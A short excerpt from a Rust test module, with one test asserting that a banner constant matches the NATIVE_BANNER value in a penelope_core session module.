    fn banner_matches_host() {
        assert_eq!(BANNER, penelope_core::session::NATIVE_BANNER);
    }
}
